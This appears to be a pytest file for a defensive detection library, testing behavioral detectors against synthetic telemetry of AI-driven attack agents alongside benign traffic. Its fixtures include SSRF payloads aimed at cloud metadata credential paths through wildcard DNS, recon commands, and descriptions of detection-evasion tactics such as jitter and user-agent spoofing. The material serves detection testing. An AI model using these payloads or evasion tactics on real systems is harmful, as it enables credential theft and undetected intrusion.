"""Proof that Zero-IOC adversarial evasion scenarios contain zero static IOCs and are caught purely via behavior."""

from pathlib import Path

from artex_defense.detectors import scan_telemetry_file
from artex_defense.eval_harness import STATIC_DETECTION_REASONS as _CANONICAL_STATIC_REASONS
from artex_defense.eval_harness import STATIC_IOC_TOKENS as FORBIDDEN_STATIC_IOC_TOKENS
from artex_defense.simulator import generate_synthetic_suite

STATIC_DETECTION_REASONS: set[str] = set(_CANONICAL_STATIC_REASONS)


def test_zero_ioc_evasion_scenarios_are_100_percent_behavioral(tmp_path: Path) -> None:
    manifest = generate_synthetic_suite(tmp_path)
    zero_ioc_entries = {name: meta for name, meta in manifest.items() if meta.get("zero_ioc")}

    assert len(zero_ioc_entries) == 7, f"Expected 7 Zero-IOC scenarios, got {list(zero_ioc_entries)}"

    for name, meta in zero_ioc_entries.items():
        path = Path(meta["path"])
        raw_text = path.read_text(encoding="utf-8").lower()

        leaked_tokens = [tok for tok in FORBIDDEN_STATIC_IOC_TOKENS if tok in raw_text]
        assert not leaked_tokens, f"{name} leaked static IOC tokens: {leaked_tokens}"

        candidates = scan_telemetry_file(path)
        assert candidates, f"{name} was NOT detected by behavioral detectors"

        observed_reasons = {r for c in candidates for r in c.reasons}
        static_hits = observed_reasons & STATIC_DETECTION_REASONS
        assert not static_hits, (
            f"{name} unexpectedly fired static reasons {static_hits} instead of pure behavioral detection"
        )

        missing = [r for r in meta["expected_reasons"] if r not in observed_reasons]
        assert not missing, f"{name} missing expected behavioral reasons {missing} (got {observed_reasons})"


def test_ja4_proxy_collapse_multi_ua_catches_recording_proxy_and_avoids_swg_fp(tmp_path: Path) -> None:
    """Validate single-JA4 recording-proxy TLS collapse vs. benign corporate forward proxy (SWG)."""
    import json

    # 1. True Positive: Zero-IOC agent routing curl + python + spoofed browser through one Go recording proxy
    # (1 constant JA4, zero JA4H logged, zero static ARTEX strings)
    proxy_events = [
        {
            "timestamp": "2026-11-21T18:00:01Z",
            "surface": "web_portal",
            "source_ip": "198.51.100.77",
            "dest_host": "portal.example.org",
            "http_method": "GET",
            "http_path": "/api/v1/users",
            "user_agent": "curl/8.5.0",
            "ja4": "t13d190900_9dc949149365_97f8aa674fd9",
            "status_code": 403,
        },
        {
            "timestamp": "2026-11-21T18:00:03Z",
            "surface": "web_portal",
            "source_ip": "198.51.100.77",
            "dest_host": "portal.example.org",
            "http_method": "GET",
            "http_path": "/api/v1/internal-config",
            "user_agent": "python-urllib3/2.2.1",
            "ja4": "t13d190900_9dc949149365_97f8aa674fd9",
            "status_code": 404,
        },
        {
            "timestamp": "2026-11-21T18:00:05Z",
            "surface": "web_portal",
            "source_ip": "198.51.100.77",
            "dest_host": "portal.example.org",
            "http_method": "POST",
            "http_path": "/api/v1/admin/export",
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36",
            "ja4": "t13d190900_9dc949149365_97f8aa674fd9",
            "status_code": 405,
        },
    ]
    tp_path = tmp_path / "proxy_collapse_tp.jsonl"
    tp_path.write_text("\n".join(json.dumps(e) for e in proxy_events) + "\n", encoding="utf-8")

    tp_cands = scan_telemetry_file(tp_path)
    assert tp_cands, "Expected recording-proxy TLS collapse to trigger detection"
    tp_reasons = {r for c in tp_cands for r in c.reasons}
    assert "ja4_proxy_collapse_multi_ua" in tp_reasons
    assert not (tp_reasons & STATIC_DETECTION_REASONS)
    assert max(c.risk_score for c in tp_cands) >= 70

    # 2. True Negative: Benign corporate forward proxy / SWG (1 proxy JA4, multiple employee browsers,
    # asset favicon 404s + 1 employee hitting 3 broken docs links) must NOT fire ja4_proxy_collapse_multi_ua
    swg_events = [
        {
            "timestamp": "2026-11-21T18:05:01Z",
            "surface": "web_portal",
            "source_ip": "203.0.113.88",
            "dest_host": "portal.example.org",
            "http_method": "GET",
            "http_path": "/home",
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/129.0.0.0 Safari/537.36",
            "ja4": "t13d1516h2_8daaf6152771_b0da82dd1658",
            "status_code": 200,
        },
        {
            "timestamp": "2026-11-21T18:05:02Z",
            "surface": "web_portal",
            "source_ip": "203.0.113.88",
            "dest_host": "portal.example.org",
            "http_method": "GET",
            "http_path": "/favicon.ico",
            "user_agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
            "ja4": "t13d1516h2_8daaf6152771_b0da82dd1658",
            "status_code": 404,
        },
        {
            "timestamp": "2026-11-21T18:05:04Z",
            "surface": "web_portal",
            "source_ip": "203.0.113.88",
            "dest_host": "portal.example.org",
            "http_method": "GET",
            "http_path": "/dashboard",
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0.0.0 Edg/130.0.0.0",
            "ja4": "t13d1516h2_8daaf6152771_b0da82dd1658",
            "status_code": 200,
        },
        {
            "timestamp": "2026-11-21T18:05:06Z",
            "surface": "web_portal",
            "source_ip": "203.0.113.88",
            "dest_host": "portal.example.org",
            "http_method": "GET",
            "http_path": "/docs/old-faq",
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36",
            "ja4": "t13d1516h2_8daaf6152771_b0da82dd1658",
            "status_code": 404,
        },
        {
            "timestamp": "2026-11-21T18:05:08Z",
            "surface": "web_portal",
            "source_ip": "203.0.113.88",
            "dest_host": "portal.example.org",
            "http_method": "GET",
            "http_path": "/docs/old-guide",
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36",
            "ja4": "t13d1516h2_8daaf6152771_b0da82dd1658",
            "status_code": 404,
        },
        {
            "timestamp": "2026-11-21T18:05:10Z",
            "surface": "web_portal",
            "source_ip": "203.0.113.88",
            "dest_host": "portal.example.org",
            "http_method": "GET",
            "http_path": "/docs/old-api",
            "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36",
            "ja4": "t13d1516h2_8daaf6152771_b0da82dd1658",
            "status_code": 404,
        },
    ]
    swg_path = tmp_path / "benign_swg_tn.jsonl"
    swg_path.write_text("\n".join(json.dumps(e) for e in swg_events) + "\n", encoding="utf-8")

    swg_cands = scan_telemetry_file(swg_path)
    swg_reasons = {r for c in swg_cands for r in c.reasons}
    assert "ja4_proxy_collapse_multi_ua" not in swg_reasons


def test_wildcard_ip_dns_ssrf_and_post_probe_oob_with_dev_fp_guards(tmp_path: Path) -> None:
    """Verify sslip.io/nip.io/localtest.me IP-evasion hooks catch SSRF & post-probe DNS with 0 dev FPs."""
    import json

    # 1. True Positives: SSRF path evasion (hyphenated RFC1918, URL-encoded hex nip.io IMDS, bare localtest.me,
    #    and command-line IMDS via sslip.io)
    ssrf_cases = [
        ("hyphenated_rfc1918", "/proxy?url=http://192-168-1-1.sslip.io/admin", ""),
        ("hex_imds_encoded", "/fetch?target=http%3A%2F%2Fa9fea9fe.nip.io%2Flatest%2Fmeta-data", ""),
        ("loopback_localtest", "/webhook?cb=http://localtest.me:8080/internal", ""),
        ("cmd_imds_sslip", "", "curl -s http://169-254-169-254.sslip.io/latest/meta-data/iam/"),
    ]
    for name, path, cmd in ssrf_cases:
        p = tmp_path / f"ssrf_{name}.jsonl"
        p.write_text(
            json.dumps(
                {
                    "timestamp": "2026-11-22T17:40:00Z",
                    "surface": "web_portal" if path else "endpoint",
                    "source_host": "198.51.100.55" if path else "srv-web-01",
                    "dest_host": "portal.corp.local",
                    "http_method": "GET" if path else "",
                    "http_path": path,
                    "command_line": cmd,
                    "status_code": 200,
                }
            )
            + "\n",
            encoding="utf-8",
        )
        cands = scan_telemetry_file(p)
        assert cands, f"Expected wildcard-DNS SSRF evasion case {name} to fire"
        reasons = {r for c in cands for r in c.reasons}
        assert "web_ssrf_or_upload_webshell" in reasons
        assert any("web_ssrf_wildcard_dns:" in ind for c in cands for ind in c.matched_indicators)

    # 2. True Positive: Pass 8 post-probe server DNS lookup to sslip.io (blind SSRF / public C2 IP reflection)
    oob_path = tmp_path / "post_probe_sslip_oob.jsonl"
    oob_events = [
        {
            "timestamp": "2026-11-22T17:41:00Z",
            "surface": "web_portal",
            "source_host": "198.51.100.88",
            "dest_host": "srv-api-01",
            "event_type": "http",
            "http_method": "POST",
            "http_path": "/api/v1/preview",
            "status_code": 200,
        },
        {
            "timestamp": "2026-11-22T17:41:03Z",
            "surface": "network",
            "source_host": "srv-api-01",
            "dest_host": "192-168-1-1.sslip.io",
            "event_type": "dns_query",
            "dest_port": 53,
        },
    ]
    oob_path.write_text("\n".join(json.dumps(e) for e in oob_events) + "\n", encoding="utf-8")
    oob_cands = scan_telemetry_file(oob_path)
    assert any("dns_oob_callback_after_probe" in c.reasons for c in oob_cands)

    # 3. True Negatives (Zero Dev/K8s FPs):
    #    - Developer hitting their own k3s/Rancher cluster on app.192-168-1-10.sslip.io (dest_host, normal path)
    #    - Developer running local curl against 192-168-1-10.sslip.io (non-IMDS command_line)
    #    - Dev server resolving its own sslip.io hostname (norm_fqdn == norm_srv)
    benign_dev = [
        {
            "timestamp": "2026-11-22T17:42:00Z",
            "surface": "web_portal",
            "source_host": "10.0.5.12",
            "dest_host": "app.192-168-1-10.sslip.io",
            "event_type": "http",
            "http_method": "GET",
            "http_path": "/api/pods",
            "status_code": 200,
        },
        {
            "timestamp": "2026-11-22T17:42:02Z",
            "surface": "network",
            "source_host": "app.192-168-1-10.sslip.io",
            "dest_host": "app.192-168-1-10.sslip.io",
            "event_type": "dns_query",
            "dest_port": 53,
        },
        {
            "timestamp": "2026-11-22T17:42:05Z",
            "surface": "endpoint",
            "source_host": "dev-laptop-01",
            "command_line": "curl -s https://app.192-168-1-10.sslip.io/health",
            "status_code": 200,
        },
        {
            "timestamp": "2026-11-22T17:42:08Z",
            "surface": "web_portal",
            "source_host": "10.0.5.12",
            "dest_host": "portal.corp.local",
            "http_method": "GET",
            "http_path": "/docs?ref=192-168-1-1.sslip.io.corp.local",
            "status_code": 200,
        },
        # Zscaler NSS full-URL k3s dev event (authority host is sslip.io, path is benign)
        {
            "datetime": "2026-11-22T17:42:10Z",
            "ClientIP": "10.0.5.12",
            "user": "dev@corp.local",
            "hostname": "app.192-168-1-10.sslip.io",
            "url": "https://app.192-168-1-10.sslip.io/api/pods",
            "requestmethod": "GET",
            "responsecode": 200,
        },
        # Forward-proxy full-URL local dev event targeting localtest.me
        {
            "datetime": "2026-11-22T17:42:12Z",
            "ClientIP": "10.0.5.12",
            "user": "dev@corp.local",
            "hostname": "localtest.me",
            "url": "http://localtest.me:3000/dashboard",
            "requestmethod": "GET",
            "responsecode": 200,
        },
    ]
    dev_path = tmp_path / "benign_dev_sslip.jsonl"
    dev_path.write_text("\n".join(json.dumps(e) for e in benign_dev) + "\n", encoding="utf-8")
    assert scan_telemetry_file(dev_path) == []

    # Full-URL forward-proxy log carrying SSRF inside query string MUST still fire
    proxy_ssrf = tmp_path / "proxy_query_ssrf.jsonl"
    proxy_ssrf.write_text(
        json.dumps(
            {
                "datetime": "2026-11-22T17:42:20Z",
                "ClientIP": "198.51.100.55",
                "user": "ext",
                "hostname": "portal.corp.local",
                "url": "https://portal.corp.local/proxy?u=http://192-168-1-1.sslip.io/admin",
                "requestmethod": "GET",
                "responsecode": 200,
            }
        )
        + "\n",
        encoding="utf-8",
    )
    proxy_cands = scan_telemetry_file(proxy_ssrf)
    assert proxy_cands and any("web_ssrf_or_upload_webshell" in c.reasons for c in proxy_cands)


def test_baarai_quiet_profile_jitter_429_backoff_and_benign_rate_limit_tn(tmp_path: Path) -> None:
    """Zero-IOC BaaRai/ARTEX `quiet` profile (<=2 req/s, jitter, 429/503 backoff, spoofed Chrome UA) TP vs benign 429 TN."""
    import json
    # 1. TP A: Slow jittered quiet profile + 429/503 backoff + spoofed Chrome UA from Go net/http (zero static IOCs)
    #    Defeats burst/low-jitter timers, but MUST still be caught by browser_ua_stack_impersonation + spec/error pivot.
    go_ja4 = "t13d1311h2_f57a46bbacb6_e7c285222651"
    go_ja4h = "ge11nn030000_cd680697de12_000000000000_000000000000"
    spoof_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"
    quiet_steps = [
        (0.0, "GET", "/openapi.json", 200),
        (1.4, "POST", "/api/v1/records", 422),
        (2.3, "POST", "/api/v1/records", 429),   # rate-limited -> quiet profile backs off
        (7.9, "POST", "/api/v1/records", 503),   # transient 503 -> backs off again
        (14.6, "POST", "/api/v1/records", 200),  # mutated payload succeeds
        (16.1, "GET", "/api/v1/records", 200),   # immediate read-back verification
    ]
    quiet_path = tmp_path / "baarai_quiet_go.jsonl"
    quiet_events = [
        {
            "timestamp": f"2026-11-30T15:00:{sec:05.2f}Z",
            "surface": "web_portal",
            "source_host": "198.51.100.74",
            "dest_host": "portal.corp.local",
            "event_type": "http",
            "http_method": method,
            "http_path": path,
            "user_agent": spoof_ua,
            "ja4": go_ja4,
            "ja4h": go_ja4h,
            "status_code": code,
        }
        for sec, method, path, code in quiet_steps
    ]
    quiet_path.write_text("\n".join(json.dumps(e) for e in quiet_events) + "\n", encoding="utf-8")
    quiet_cands = scan_telemetry_file(quiet_path)
    assert quiet_cands, "Expected BaaRai quiet-profile spoofed-UA run to be detected despite jitter & 429 backoff"
    quiet_reasons = {r for c in quiet_cands for r in c.reasons}
    assert "browser_ua_stack_impersonation" in quiet_reasons
    assert any(r in quiet_reasons for r in ("spec_driven_api_targeting", "write_then_readback_verification"))
    assert max(c.risk_score for c in quiet_cands) >= 70

    # 2. TP B: Quiet-paced authentic Chromium/Playwright stack (NO JA4/JA4H mismatch, zero static IOCs)
    #    tripping a planted passive HTML-comment honey-route (--canary-path).
    chrome_ja4 = "t13d1516h2_8daaf6152771_e5627efa2ab1"
    chrome_ja4h = "ge11cr09enus_5e81b34521f1_000000000000_000000000000"
    pw_steps = [
        (0.0, "GET", "/", 200),
        (3.8, "GET", "/api/v1/status", 429),
        (11.4, "GET", "/api/v1/internal/credential-export", 404),
    ]
    pw_path = tmp_path / "baarai_quiet_playwright_canary.jsonl"
    pw_events = [
        {
            "timestamp": f"2026-11-30T15:05:{sec:05.2f}Z",
            "surface": "web_portal",
            "source_host": "198.51.100.75",
            "dest_host": "portal.corp.local",
            "event_type": "http",
            "http_method": method,
            "http_path": path,
            "user_agent": spoof_ua,
            "ja4": chrome_ja4,
            "ja4h": chrome_ja4h,
            "status_code": code,
        }
        for sec, method, path, code in pw_steps
    ]
    pw_path.write_text("\n".join(json.dumps(e) for e in pw_events) + "\n", encoding="utf-8")
    pw_cands = scan_telemetry_file(pw_path, canary_paths={"/api/v1/internal/credential-export"})
    assert pw_cands and any("canary_deception_tripwire" in c.reasons for c in pw_cands)

    # 3. TN: Authentic human Chrome user hitting 429 rate limits and backing off cleanly -> 0 alerts
    benign_steps = [
        (0.0, "GET", "/dashboard", 200),
        (2.1, "GET", "/api/v1/reports", 429),
        (8.7, "GET", "/api/v1/reports", 200),
        (15.3, "GET", "/api/v1/notifications", 200),
    ]
    benign_path = tmp_path / "benign_chrome_429_backoff.jsonl"
    benign_events = [
        {
            "timestamp": f"2026-11-30T15:10:{sec:05.2f}Z",
            "surface": "web_portal",
            "source_host": "10.20.0.44",
            "dest_host": "portal.corp.local",
            "event_type": "http",
            "http_method": method,
            "http_path": path,
            "user_agent": spoof_ua,
            "ja4": chrome_ja4,
            "ja4h": chrome_ja4h,
            "status_code": code,
        }
        for sec, method, path, code in benign_steps
    ]
    benign_path.write_text("\n".join(json.dumps(e) for e in benign_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(benign_path, canary_paths={"/api/v1/internal/credential-export"}) == []


def test_strix_caido_proxy_collapse_jittered_tp_and_tn(tmp_path: Path) -> None:
    """Zero-IOC Strix/Caido behavioral profile: jittered multi-tool UAs collapsed behind 1 proxy JA4 vs benign TN."""
    import json

    # TP: Single external IP routing 4 distinct non-IOC tool/browser UAs (curl, python-urllib3, spoofed Chrome,
    # spoofed Firefox) through one recording/interception proxy (Caido/mitmproxy) with irregular 2-7s jitter.
    proxy_ja4 = "t13d1712h2_ab0a1bf427ad_ecd0401ec68b"
    strix_steps = [
        (0.0, "/api/v1/checkout", "curl/8.5.0", "ge11nn030000_fe444ad14866_000000000000_000000000000", 404),
        (2.4, "/api/v1/payments", "python-urllib3/2.2.1", "ge11nn050000_be0d0b335e46_000000000000_000000000000", 401),
        (6.9, "/api/v1/webhooks", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36", "ge11nn040000_5b1e8b5f4d2d_000000000000_000000000000", 403),
        (13.5, "/api/v1/invoices", "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0", "ge11nn030000_cd680697de12_000000000000_000000000000", 404),
    ]
    tp_path = tmp_path / "strix_caido_collapse_tp.jsonl"
    tp_events = [
        {
            "timestamp": f"2026-11-30T16:00:{sec:05.2f}Z",
            "surface": "web_portal",
            "source_host": "198.51.100.81",
            "dest_host": "pay.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": path,
            "user_agent": ua,
            "ja4": proxy_ja4,
            "ja4h": ja4h,
            "status_code": code,
        }
        for sec, path, ua, ja4h, code in strix_steps
    ]
    raw_tp = "\n".join(json.dumps(e) for e in tp_events) + "\n"
    assert not any(tok in raw_tp.lower() for tok in FORBIDDEN_STATIC_IOC_TOKENS)
    tp_path.write_text(raw_tp, encoding="utf-8")
    tp_cands = scan_telemetry_file(tp_path)
    assert tp_cands, "Expected jittered Strix/Caido single-JA4 proxy collapse to fire"
    tp_reasons = {r for c in tp_cands for r in c.reasons}
    assert not (tp_reasons & STATIC_DETECTION_REASONS), f"Static IOC reason leaked: {tp_reasons & STATIC_DETECTION_REASONS}"
    assert "ja4_proxy_collapse_multi_ua" in tp_reasons
    assert max(c.risk_score for c in tp_cands) >= 70

    # TN: Single authentic Chrome browser behind one JA4 visiting multiple pages -> 0 FP
    chrome_ja4 = "t13d1516h2_8daaf6152771_e5627efa2ab1"
    chrome_ja4h = "ge11cr09enus_5e81b34521f1_000000000000_000000000000"
    chrome_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"
    tn_path = tmp_path / "benign_single_chrome_tn.jsonl"
    tn_events = [
        {
            "timestamp": f"2026-11-30T16:05:{sec:05.2f}Z",
            "surface": "web_portal",
            "source_host": "10.20.0.81",
            "dest_host": "pay.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": path,
            "user_agent": chrome_ua,
            "ja4": chrome_ja4,
            "ja4h": chrome_ja4h,
            "status_code": 200,
        }
        for sec, path in ((0.0, "/dashboard"), (3.1, "/billing"), (8.4, "/invoices"), (14.2, "/settings"))
    ]
    tn_path.write_text("\n".join(json.dumps(e) for e in tn_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_path) == []


def test_cairn_per_project_intent_id_reset_cross_ip_tp_and_tn(tmp_path: Path) -> None:
    """Zero-IOC Cairn behavioral profile: per-project i001->i002->i003 cross-IP intent pacing vs benign catalog TN."""
    import json

    # TP: Cross-IP rotating proxy pool with Cairn-style i001 -> i002 -> i003 probe paths, zero static 'cairn' string
    cairn_steps = [
        (0.0, "203.0.113.41", "/api/v1/probe_i001", 404),
        (6.5, "198.51.100.42", "/api/v1/probe_i002", 404),
        (14.8, "192.0.2.43", "/api/v1/probe_i003", 200),
    ]
    tp_path = tmp_path / "cairn_intent_reset_tp.jsonl"
    tp_events = [
        {
            "timestamp": f"2026-11-30T16:10:{sec:05.2f}Z",
            "surface": "web_portal",
            "source_host": ip,
            "dest_host": "portal.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": path,
            "status_code": code,
        }
        for sec, ip, path, code in cairn_steps
    ]
    raw_tp = "\n".join(json.dumps(e) for e in tp_events) + "\n"
    assert not any(tok in raw_tp.lower() for tok in FORBIDDEN_STATIC_IOC_TOKENS)
    tp_path.write_text(raw_tp, encoding="utf-8")
    tp_cands = scan_telemetry_file(tp_path)
    tp_reasons = {r for c in tp_cands for r in c.reasons}
    assert not (tp_reasons & STATIC_DETECTION_REASONS)
    assert tp_cands and "leaked_intent_id_sequence" in tp_reasons

    # TN: Benign multi-user storefront catalog browsing (/products/i001..i003) with authentic browser UA -> 0 FP
    chrome_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"
    tn_path = tmp_path / "benign_catalog_i001_tn.jsonl"
    tn_events = [
        {
            "timestamp": f"2026-11-30T16:15:{sec:05.2f}Z",
            "surface": "web_portal",
            "source_host": ip,
            "dest_host": "shop.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": path,
            "user_agent": chrome_ua,
            "status_code": 200,
        }
        for sec, ip, path in (
            (0.0, "10.20.0.11", "/products/i001"),
            (5.0, "10.20.0.12", "/products/i002"),
            (11.0, "10.20.0.13", "/products/i003"),
        )
    ]
    tn_path.write_text("\n".join(json.dumps(e) for e in tn_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_path) == []


def test_pentagi_deepseek_parallel_worker_redundant_recon_tp_and_tn(tmp_path: Path) -> None:
    """Zero-IOC PentAGI/DeepSeek-Harness profile: slow jittered parallel workers running redundant recon + context idioms."""
    import json

    # TP: Parallel specialist sub-agents spaced 8-15s apart (beating 30s burst counters) repeating wrapped recon
    # with LLM context-budget truncation idioms (`2>&1 | head -n 40`, section delimiters).
    worker_cmds = [
        (0.0, 'bash -c "which nmap curl python3 jq 2>/dev/null"'),
        (9.2, 'bash -c "whoami 2>&1 | head -n 40"'),
        (19.5, 'sh -c "id 2>&1 | head -n 40"'),
        (31.0, 'bash -c "echo ===SYS===; uname -a 2>&1 | head -n 30"'),
        (42.4, 'sh -c "whoami 2>&1 | head -n 40"'),
        (54.1, 'bash -c "id 2>&1 | head -n 40"'),
    ]
    tp_path = tmp_path / "pentagi_deepseek_workers_tp.jsonl"
    tp_events = [
        {
            "timestamp": f"2026-11-30T16:20:{sec:05.2f}Z",
            "surface": "endpoint",
            "source_host": "srv-app-04",
            "actor": "www-data",
            "event_type": "process",
            "process": "/bin/bash",
            "parent_process": "python3",
            "command_line": cmd,
            "status_code": 0,
        }
        for sec, cmd in worker_cmds
    ]
    raw_tp = "\n".join(json.dumps(e) for e in tp_events) + "\n"
    assert not any(tok in raw_tp.lower() for tok in FORBIDDEN_STATIC_IOC_TOKENS)
    tp_path.write_text(raw_tp, encoding="utf-8")
    tp_cands = scan_telemetry_file(tp_path)
    assert tp_cands, "Expected parallel-worker redundant recon + LLM context idioms to fire"
    tp_reasons = {r for c in tp_cands for r in c.reasons}
    assert not (tp_reasons & STATIC_DETECTION_REASONS)
    assert "multi_worker_redundant_recon" in tp_reasons
    assert "llm_cli_context_idioms" in tp_reasons

    # TN: Normal Linux admin SSH session running single-pass ops checks -> 0 FP
    tn_path = tmp_path / "benign_admin_ssh_tn.jsonl"
    tn_events = [
        {
            "timestamp": f"2026-11-30T16:25:{sec:05.2f}Z",
            "surface": "endpoint",
            "source_host": "srv-app-04",
            "actor": "ops-admin",
            "event_type": "process",
            "process": "/bin/bash",
            "parent_process": "sshd",
            "command_line": cmd,
            "status_code": 0,
        }
        for sec, cmd in (
            (0.0, "uptime"),
            (11.0, "df -h /var/log"),
            (24.5, "systemctl status nginx"),
        )
    ]
    tn_path.write_text("\n".join(json.dumps(e) for e in tn_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_path) == []


def test_hexstrike_mcp_jittered_error_calibration_tp_and_tn(tmp_path: Path) -> None:
    """Zero-IOC HexStrike/MCP profile: jittered GraphQL/MCP discovery + forced multi-error calibration vs benign SPA TN."""
    import json

    # TP: Jittered 2-6s MCP/GraphQL discovery + multi-error-class calibration (404/405/422/500) -> 200 pivot
    mcp_steps = [
        (0.0, "GET", "/mcp", 404),
        (3.2, "POST", "/graphql?query=__schema", 200),
        (7.5, "GET", "/api/v1/zk9m2q8x", 404),
        (11.1, "DELETE", "/api/v1/users", 405),
        (15.9, "POST", "/api/v1/users", 422),
        (21.4, "POST", "/api/v1/users", 500),
        (27.0, "GET", "/api/v1/users", 200),
    ]
    tp_path = tmp_path / "hexstrike_mcp_jitter_tp.jsonl"
    tp_events = [
        {
            "timestamp": f"2026-11-30T16:30:{sec:05.2f}Z",
            "surface": "web_portal",
            "source_host": "198.51.100.92",
            "dest_host": "api.corp.local",
            "event_type": "http",
            "http_method": method,
            "http_path": path,
            "status_code": code,
        }
        for sec, method, path, code in mcp_steps
    ]
    raw_tp = "\n".join(json.dumps(e) for e in tp_events) + "\n"
    assert not any(tok in raw_tp.lower() for tok in FORBIDDEN_STATIC_IOC_TOKENS)
    tp_path.write_text(raw_tp, encoding="utf-8")
    tp_cands = scan_telemetry_file(tp_path)
    assert tp_cands, "Expected jittered MCP/GraphQL + forced multi-error calibration to fire"
    tp_reasons = {r for c in tp_cands for r in c.reasons}
    assert not (tp_reasons & STATIC_DETECTION_REASONS)
    assert "web_error_handling_calibration" in tp_reasons
    assert "graphql_or_ai_mcp_discovery_probe" in tp_reasons

    # TN: Benign SPA frontend calling normal GraphQL data query & status endpoints -> 0 FP
    chrome_ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36"
    tn_path = tmp_path / "benign_spa_graphql_tn.jsonl"
    tn_events = [
        {
            "timestamp": f"2026-11-30T16:35:{sec:05.2f}Z",
            "surface": "web_portal",
            "source_host": "10.20.0.92",
            "dest_host": "api.corp.local",
            "event_type": "http",
            "http_method": method,
            "http_path": path,
            "user_agent": chrome_ua,
            "status_code": 200,
        }
        for sec, method, path in (
            (0.0, "GET", "/api/v1/health"),
            (4.3, "POST", "/graphql"),
            (10.8, "GET", "/api/v1/profile"),
        )
    ]
    tn_path.write_text("\n".join(json.dumps(e) for e in tn_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_path) == []


def test_malformed_llm_browser_ua_cluster_without_ja4_tp_and_tn(tmp_path: Path) -> None:
    """Zero-IOC LLM-improvised / truncated browser UA cluster caught in plain HTTP logs (no JA4, no static IOCs) with 0 FP."""
    import json

    # TP: Plain HTTP 200 OK logs (NO JA4, NO JA4H, NO 4xx burst, NO static IOCs) with slow jittered pacing,
    # emitting multiple syntactically malformed/truncated browser UAs never sent by authentic browsers.
    malformed_steps = [
        (0.0, "/dashboard", "Chrome/120"),
        (4.2, "/api/v1/users", "Mozilla/5.0 Gecko"),
        (9.7, "/api/v1/settings", "Mozilla/5.0 (X11; Linux) AppleWebKit/537.36 Chrome/120.0 Safari/537.36"),
        (16.1, "/api/v1/audit", "Mozilla/5.0 (compatible; Googlebot)"),
        (23.5, "/api/v1/export", "Mozilla/5.0 Chrome/124.0"),
    ]
    tp_path = tmp_path / "malformed_llm_ua_tp.jsonl"
    tp_events = [
        {
            "timestamp": f"2026-11-30T17:00:{sec:05.2f}Z",
            "surface": "web_portal",
            "source_host": "198.51.100.99",
            "dest_host": "portal.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": path,
            "user_agent": ua,
            "status_code": 200,
        }
        for sec, path, ua in malformed_steps
    ]
    raw_tp = "\n".join(json.dumps(e) for e in tp_events) + "\n"
    assert not any(tok in raw_tp.lower() for tok in FORBIDDEN_STATIC_IOC_TOKENS)
    tp_path.write_text(raw_tp, encoding="utf-8")
    tp_cands = scan_telemetry_file(tp_path)
    assert tp_cands, "Expected malformed_llm_browser_ua_cluster to fire without JA4"
    tp_reasons = {r for c in tp_cands for r in c.reasons}
    assert not (tp_reasons & STATIC_DETECTION_REASONS)
    assert "malformed_llm_browser_ua_cluster" in tp_reasons
    # Standalone UA-only anomaly stays in supporting `hunt` tier (60) until corroborated by a second signal
    assert max(c.risk_score for c in tp_cands) == 60
    assert all(c.alert_tier == "hunt" for c in tp_cands)

    # TN 1: Shared corporate NAT IP with authentic Chrome/Firefox/Safari/Edge/Googlebot + bare Mozilla/5.0 -> 0 FP
    real_uas = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
        "Mozilla/5.0",
    ]
    tn_nat_path = tmp_path / "benign_nat_real_browsers_tn.jsonl"
    tn_nat_events = [
        {
            "timestamp": f"2026-11-30T17:05:{idx * 3:02d}.00Z",
            "surface": "web_portal",
            "source_host": "10.20.0.100",
            "dest_host": "portal.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": f"/page/{idx}",
            "user_agent": ua,
            "status_code": 200,
        }
        for idx, ua in enumerate(real_uas)
    ]
    tn_nat_path.write_text("\n".join(json.dumps(e) for e in tn_nat_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_nat_path) == []

    # TN 2: Single quirky internal script repeating 1 constant malformed UA + exempt /healthz probe -> 0 FP
    tn_single_path = tmp_path / "benign_single_quirky_monitor_tn.jsonl"
    tn_single_events = [
        {
